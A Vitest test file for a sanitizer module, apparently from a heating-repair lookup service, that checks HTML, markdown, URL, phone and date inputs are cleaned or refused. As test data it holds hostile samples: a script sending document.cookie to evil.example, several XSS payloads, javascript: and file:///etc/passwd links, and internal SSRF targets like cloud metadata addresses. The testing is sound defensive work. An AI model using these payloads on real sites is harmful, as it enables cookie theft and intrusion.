import { describe, expect, it } from 'vitest'
import { extractPhone, hostOf, safeHttpUrl, sanitizeText, toIsoDate } from './sanitize'

describe('sanitizeText: markup', () => {
  it('removes script elements together with their content', () => {
    const dirty = 'F28 means ignition failure.<script>fetch("https://evil.example/?c=" + document.cookie)</script> Check the gas valve.'
    expect(sanitizeText(dirty, 500)).toBe('F28 means ignition failure. Check the gas valve.')
  })

  it('removes script elements in any spelling, with attributes, unclosed or nested in other markup', () => {
    expect(sanitizeText('a<SCRIPT SRC="https://evil.example/x.js"></SCRIPT>b', 100)).toBe('a b')
    expect(sanitizeText('a<script >alert(1)</script\n>b', 100)).toBe('a b')
    expect(sanitizeText('safe text<script>alert(1) and everything after it', 100)).toBe('safe text')
    expect(sanitizeText('<div><p>Reset: hold <b>mode</b> for 5 s</p><style>p{color:red}</style></div>', 100)).toBe('Reset: hold mode for 5 s')
  })

  it('removes event handlers, frames, comments and other active content', () => {
    expect(sanitizeText('<img src=x onerror="alert(1)">Pressure too low', 100)).toBe('Pressure too low')
    expect(sanitizeText('before<iframe src="https://evil.example"></iframe>after', 100)).toBe('before after')
    expect(sanitizeText('before<!-- <script>alert(1)</script> -->after', 100)).toBe('before after')
    expect(sanitizeText('<svg onload=alert(1)><text>hidden</text></svg>visible', 100)).toBe('visible')
  })

  it('does not let encoded markup through, however often it was encoded', () => {
    expect(sanitizeText('ok &lt;script&gt;alert(1)&lt;/script&gt; done', 100)).toBe('ok done')
    expect(sanitizeText('ok &amp;lt;script&amp;gt;alert(1)&amp;lt;/script&amp;gt; done', 100)).toBe('ok done')
    expect(sanitizeText('ok &#60;script&#62;alert(1)&#x3C;/script&#x3E; done', 100)).toBe('ok done')
    const deep = sanitizeText('&amp;amp;amp;amp;lt;script&amp;amp;amp;amp;gt;alert(1)', 200)
    expect(deep).not.toMatch(/<\s*script/i)
  })

  it('never leaves an opening tag behind, not even from an unclosed one', () => {
    const samples = ['<img src=x onerror=alert(1)', 'text <a href="javascript:alert(1)"', '<<script>script>alert(1)<</script>/script>', '<scr<script>ipt>alert(1)</scr</script>ipt>']
    for (const sample of samples) expect(sanitizeText(sample, 300)).not.toMatch(/<[A-Za-z/!?]/)
  })

  it('keeps comparison signs that are not markup', () => {
    expect(sanitizeText('Fill up if pressure < 0.8 bar or temperature > 60 °C', 100)).toBe('Fill up if pressure < 0.8 bar or temperature > 60 °C')
  })

  it('decodes common entities into text', () => {
    expect(sanitizeText('Sp&uuml;lmaschine &amp; Trockner&nbsp;&ndash; 5&deg;C', 100)).toBe('Spülmaschine & Trockner – 5°C')
  })
})

describe('sanitizeText: whitespace, length and hidden characters', () => {
  it('collapses whitespace', () => {
    expect(sanitizeText('  one\n\n\ttwo \r\n three  ', 100)).toBe('one two three')
  })

  it('caps very long text and marks the cut', () => {
    const capped = sanitizeText('Wort '.repeat(100_000), 300)
    expect(capped.length).toBeLessThanOrEqual(300)
    expect(capped.endsWith('…')).toBe(true)
    expect(capped.startsWith('Wort Wort')).toBe(true)
  })

  it('does not split a character when cutting', () => {
    const capped = sanitizeText('😀'.repeat(50), 10)
    expect(capped.length).toBeLessThanOrEqual(10)
    expect(capped).toBe(`${'😀'.repeat(4)}…`)
  })

  it('handles megabytes of hostile input quickly', () => {
    const started = performance.now()
    const samples = ['<'.repeat(2_000_000), '<a'.repeat(1_000_000), '<script>'.repeat(300_000), '&amp;'.repeat(500_000), '<!--'.repeat(500_000), `${'<b '.repeat(200_000)}>`]
    for (const sample of samples) expect(sanitizeText(sample, 200).length).toBeLessThanOrEqual(200)
    expect(performance.now() - started).toBeLessThan(2000)
  })

  it('drops zero-width, bidirectional and tag characters that can hide text', () => {
    const hidden = 'Reset​ the‮ boiler﻿ \u{E0049}\u{E0067}\u{E006E}now'
    expect(sanitizeText(hidden, 100)).toBe('Reset the boiler now')
    expect(sanitizeText('a\u0000b\u0007c', 100)).toBe('a b c')
  })

  it('returns an empty string for anything that is not text', () => {
    expect(sanitizeText(undefined, 100)).toBe('')
    expect(sanitizeText({ toString: () => '<script>' }, 100)).toBe('')
    expect(sanitizeText('text', 0)).toBe('')
  })
})

describe('sanitizeText: markdown and links inside text', () => {
  it('reduces markdown to its words', () => {
    const markdown = '## Fehler F28\n\n- **Ursache:** kein Gas\n- [Anleitung](https://example.com/manual.pdf)\n> ![Bild](https://example.com/a.png) `Reset`'
    expect(sanitizeText(markdown, 200)).toBe('Fehler F28 Ursache: kein Gas Anleitung Bild Reset')
  })

  it('removes links with schemes other than http and https', () => {
    expect(sanitizeText('click javascript:alert(document.cookie) or data:text/html;base64,PHNjcmlwdD4= now', 200)).toBe('click or now')
    expect(sanitizeText('see ftp://files.example/a and file:///etc/passwd and https://example.com/ok', 200)).toBe('see and and https://example.com/ok')
    expect(sanitizeText('[open](javascript:alert(1))', 200)).not.toContain('javascript:')
  })
})

describe('safeHttpUrl', () => {
  it('accepts plain http and https links and normalises them', () => {
    expect(safeHttpUrl('https://www.vaillant.de/heizung/fehlercodes/f28/')).toBe('https://www.vaillant.de/heizung/fehlercodes/f28/')
    expect(safeHttpUrl('  HTTP://Example.com/Manual.pdf?page=3#f28 ')).toBe('http://example.com/Manual.pdf?page=3#f28')
    expect(safeHttpUrl('https://bücher.example/a')).toBe('https://xn--bcher-kva.example/a')
  })

  it.each([
    'javascript:alert(1)',
    'JAVASCRIPT:alert(1)',
    'java\tscript:alert(1)',
    'data:text/html,<script>alert(1)</script>',
    'vbscript:msgbox(1)',
    'file:///etc/passwd',
    'ftp://files.example/manual.pdf',
    'blob:https://example.com/123',
    'mailto:max@example.com',
    'tel:+49301234567',
    '//example.com/protocol-relative',
    '/relative/path',
    'example.com/no-scheme',
    '',
  ])('refuses %s', value => {
    expect(safeHttpUrl(value)).toBeUndefined()
  })

  it('refuses links that hide their real target or carry credentials', () => {
    expect(safeHttpUrl('https://vaillant.de@evil.example/manual')).toBeUndefined()
    expect(safeHttpUrl('https://user:secret@example.com/')).toBeUndefined()
    expect(safeHttpUrl('https://example.com/a b')).toBeUndefined()
    expect(safeHttpUrl('https://example.com/"><script>alert(1)</script>')).toBeUndefined()
    expect(safeHttpUrl('https://example.com/‮gpj.exe')).toBeUndefined()
  })

  it('refuses addresses inside a network', () => {
    for (const internal of ['http://localhost:8787/api/staff/inbox', 'http://127.0.0.1/', 'http://2130706433/', 'http://[::1]/', 'http://192.168.1.1/admin', 'http://169.254.169.254/latest/meta-data', 'http://printer/', 'http://nas.local/', 'https://wiki.internal/']) {
      expect(safeHttpUrl(internal)).toBeUndefined()
    }
  })

  it('refuses what is not a string or far too long', () => {
    expect(safeHttpUrl(undefined)).toBeUndefined()
    expect(safeHttpUrl(42)).toBeUndefined()
    expect(safeHttpUrl({ href: 'https://example.com' })).toBeUndefined()
    expect(safeHttpUrl(`https://example.com/${'a'.repeat(3000)}`)).toBeUndefined()
  })

  it('names the host without the www prefix', () => {
    expect(hostOf('https://www.vaillant.de/heizung')).toBe('vaillant.de')
    expect(hostOf('not a url')).toBe('')
  })
})

describe('extractPhone and toIsoDate', () => {
  it('finds a business number with a trunk or country prefix', () => {
    expect(extractPhone('Sanitär Notdienst Berlin, Tel. 030 1234567, 24 Stunden')).toBe('030 1234567')
    expect(extractPhone('Call +49 30 123 45 67 now')).toBe('+49 30 123 45 67')
    expect(extractPhone('Hotline (0800) 123-4567')).toBe('(0800) 123-4567')
  })

  it('does not take dates, prices or article numbers for a number', () => {
    expect(extractPhone('Stand 01-12-2026, ab 89 Euro, Art. 33265003, seit 2015')).toBeUndefined()
    expect(extractPhone('Anfahrt 0 Euro, 10115 Berlin')).toBeUndefined()
    expect(extractPhone('')).toBeUndefined()
  })

  it('turns provider dates into ISO timestamps and drops what is no date', () => {
    expect(toIsoDate('Tue, 11 Mar 2025 17:00:00 GMT')).toBe('2025-03-11T17:00:00.000Z')
    expect(toIsoDate('2026-11-28T09:30:00Z')).toBe('2026-11-28T09:30:00.000Z')
    expect(toIsoDate('<script>alert(1)</script>')).toBeUndefined()
    expect(toIsoDate('0001-01-01')).toBeUndefined()
    expect(toIsoDate(null)).toBeUndefined()
    expect(toIsoDate(1764320000000)).toBeUndefined()
  })
})
